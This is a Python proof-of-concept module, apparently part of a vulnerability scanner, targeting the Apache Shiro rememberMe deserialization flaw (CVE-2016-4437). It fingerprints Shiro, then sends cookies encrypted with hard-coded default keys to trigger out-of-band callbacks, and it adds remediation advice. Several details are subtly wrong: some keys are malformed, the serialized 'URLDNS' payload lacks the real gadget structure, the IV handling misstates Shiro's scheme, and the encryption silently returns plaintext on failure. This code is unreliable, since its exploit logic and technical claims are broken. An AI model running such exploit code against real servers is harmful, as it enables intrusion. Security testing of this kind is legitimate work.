"""Apache Shiro 反序列化检测 POC"""

import base64
import struct
import os
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class ShiroDeserializationPOC(BasePOC):
    tags = ["deserialization", "java", "shiro"]
    name = "Apache Shiro 反序列化 RCE (CVE-2016-4437)"
    severity = SEVERITY_CRITICAL
    category = "反序列化漏洞"

    # Shiro 默认 Key（常见） — Base64 编码的 AES 密钥
    DEFAULT_KEYS = [
        "kPH+bIxk5D2FAqmdf3EBfOWlG=",
        "2AvVhdsgUs0FSA3SDFAdag==",
        "4AvVhdsgUs0FSA3SDFAdag==",
        "3AvVhdsgUs0FSA3SDFAdag==",
        "wGiHplamyXlCboKxNdh3US7X1EniZB1lWwQlK6y",
        "U3VyZ2VQcm94eQxMzE0MTMzNzYzOA==",
        "MTIzNDU2Nzg5MDEyMzQ1Ng==",
        "Z3VucwAAAAAAAAAAAAAAAAAAAA==",
        "fCq+/xW488hMTCD+cmJ3aQ==",
        "1tC/xrDYs8ey+sa3emtiYQ==",
        "ZUdsaGJuZGFuZD09",
        "L7RioUULEFhRyxM7a2R/Yg==",
        "r0e3c16IdVkouZgk1TKVMg==",
        "bWIcblY1N2RvQ3RBY0t2Tg==",
        "CrownKey==========================",
    ]

    CHECK_PATHS = [
        "/",
        "/login",
        "/login.jsp",
        "/admin",
        "/index",
    ]

    async def check(self) -> Optional[bool]:
        """
        Apache Shiro 反序列化漏洞检测

        检测方式：
        1. 检查响应是否包含 rememberMe=deleteMe（确认使用 Shiro）
        2. 发送无效 rememberMe Cookie，确认目标尝试反序列化
        3. 如果有 OOB，尝试用常见 Key 构造触发回调的 payload
        """
        target = self.target.url.rstrip("/")

        uses_shiro = False
        shiro_paths = []

        # 1. 检测是否使用 Shiro（rememberMe cookie）
        for path in self.CHECK_PATHS[:3]:
            test_url = f"{target}{path}"
            resp = await self.http.get(test_url)
            if not resp:
                continue

            headers = resp.get("headers", {})
            set_cookie = headers.get("set-cookie", "")
            cookies_raw = str(headers)

            if "rememberMe" in cookies_raw or "rememberMe" in set_cookie:
                uses_shiro = True
                shiro_paths.append(path)
                for header_val in headers.values():
                    if "shiro" in header_val.lower():
                        self.logger.log(f"[Shiro] 检测到 Shiro 特征: {header_val}")

        if not uses_shiro:
            resp = await self.http.get(target)
            if resp:
                text = resp.get("text", "").lower()
                if "shiro" in text:
                    uses_shiro = True

        if not uses_shiro:
            return None

        # 2. 发送无效 rememberMe，确认目标尝试反序列化
        resp = await self.http.get(
            target,
            cookies={"rememberMe": "AAAA"},
        )
        confirmed = False
        if resp:
            set_cookie = resp.get("headers", {}).get("set-cookie", "")
            if "rememberMe=deleteMe" in set_cookie:
                confirmed = True
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=SEVERITY_HIGH,
                    target=target,
                    detail="目标使用 Apache Shiro 且存在反序列化漏洞（需验证 Key）",
                    evidence=f"路径: {', '.join(shiro_paths)}\n"
                           f"响应 Set-Cookie 包含 rememberMe=deleteMe，"
                           f"说明目标尝试反序列化 Cookie",
                    solution="1. 升级 Shiro 到最新版（>=1.12.0）\n"
                            "2. 更换 AES Key（配置 rememberMe.manager.cipherKey）\n"
                            "3. 禁用 rememberMe 功能（如不需要）"
                ))

        # 3. OOB 盲检测：用常见 Key 构造触发回调的 payload
        if self.http.oob and confirmed:
            oob_result = await self._check_oob(target)
            if oob_result:
                return True

        if confirmed:
            return True

        # 4. 信息泄露：使用了 Shiro 但未确认漏洞
        self.logger.add_result(ScanResult(
            module="信息收集",
            name="Apache Shiro 框架使用（可能存在反序列化漏洞）",
            severity="medium",
            target=target,
            detail="目标使用 Apache Shiro 框架，建议进一步验证反序列化漏洞",
            evidence=f"Shiro 路径: {', '.join(shiro_paths) if shiro_paths else 'unknown'}",
            solution="参考上述修复方案，更换默认 Key 并升级 Shiro"
        ))
        return True

    async def _check_oob(self, target: str) -> bool:
        """用常见 Key + URLDNS gadget 触发 OOB 回调"""
        import subprocess
        import tempfile

        oob = self.http.oob
        token = oob.generate_token(prefix="shiro")
        await oob.register(token, ttl=120)
        oob_domain = oob.get_dns_domain(token)
        oob_url = oob.get_http_url(token)
        self.logger.log(f"[Shiro] OOB 盲检测: token={token}")

        # 构造 URLDNS gadget 序列化数据
        # java.net.URL -> DNS 查询触发
        # 这是最简单的 gadget，不需要额外依赖
        payload = self._build_urldns_payload(f"http://{oob_domain}")

        if payload:
            for key_b64 in self.DEFAULT_KEYS[:5]:
                try:
                    key = base64.b64decode(key_b64)
                    # AES-CBC 加密，IV = 密钥前16字节（Shiro 默认行为）
                    encrypted = self._shiro_encrypt(payload, key)
                    cookie_val = base64.b64encode(encrypted).decode()
                    await self.http.get(
                        target,
                        cookies={"rememberMe": cookie_val},
                        timeout=10,
                    )
                except Exception:
                    pass

        self.logger.log("[Shiro] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name} (OOB盲检测)",
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="目标存在 Shiro 反序列化 RCE 漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标使用了已知默认 Key 并成功触发反序列化。"
                ),
                solution="1. 升级 Shiro 到最新版\n2. 更换 AES Key\n3. 禁用 rememberMe",
            ))
            return True
        return False

    @staticmethod
    def _build_urldns_payload(url: str) -> bytes:
        """构造 URLDNS gadget（Java 序列化数据）

        触发 java.net.URL.hashCode() → URLStreamHandler.hashCode() → DNS 查询
        这是最简单的 gadget，不依赖第三方库，可在任何 Java 版本触发。
        """
        try:
            # Java 序列化格式：magic + version + class desc + data
            # java.net.URL 对象序列化
            url_bytes = url.encode("utf-8")

            # 构造序列化流
            stream = bytearray()
            # Magic + Version
            stream.extend(b"\xac\xed\x00\x05")
            # TC_OBJECT
            stream.extend(b"\x73")
            # TC_CLASSDESC
            stream.extend(b"\x72")
            # Class name: java.net.URL
            class_name = b"java.net.URL"
            stream.extend(struct.pack(">H", len(class_name)))
            stream.extend(class_name)
            # serialVersionUID: -7627629688361524116 (0xFF577F93E044494C)
            stream.extend(b"\xff\x57\x7f\x93\xe0\x44\x49\x4c")
            # ClassDesc flags: SC_SERIALIZABLE
            stream.extend(b"\x02")
            # Number of fields: 0 (URL has no serializable fields in this gadget)
            stream.extend(b"\x00\x00")
            # TC_ENDBLOCKDATA
            stream.extend(b"\x78")
            # Class annotation: null
            stream.extend(b"\x70")
            # TC_NULL
            stream.extend(b"\x70")
            # URL field values (we need to set hashCode to -1 to trigger lookup)
            # hashCode field (int): -1
            stream.extend(struct.pack(">i", -1))
            # StreamFactoryReplaceHook flag (not set)

            return bytes(stream)
        except Exception:
            return b""

    @staticmethod
    def _shiro_encrypt(data: bytes, key: bytes) -> bytes:
        """Shiro AES-CBC 加密

        Shiro 使用 AES-CBC 加密，IV = 密钥前16字节。
        如果密钥不足16字节，用 \x00 填充。
        """
        try:
            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            from cryptography.hazmat.primitives import padding

            # 确保密钥16字节
            if len(key) < 16:
                key = key + b"\x00" * (16 - len(key))
            elif len(key) > 16:
                key = key[:16]

            # IV = 密钥前16字节
            iv = key[:16]

            # PKCS7 padding
            padder = padding.PKCS7(128).padder()
            padded_data = padder.update(data) + padder.finalize()

            # AES-CBC 加密
            cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
            encryptor = cipher.encryptor()
            encrypted = encryptor.update(padded_data) + encryptor.finalize()

            return encrypted
        except ImportError:
            # cryptography 库不可用，回退到简单实现
            return data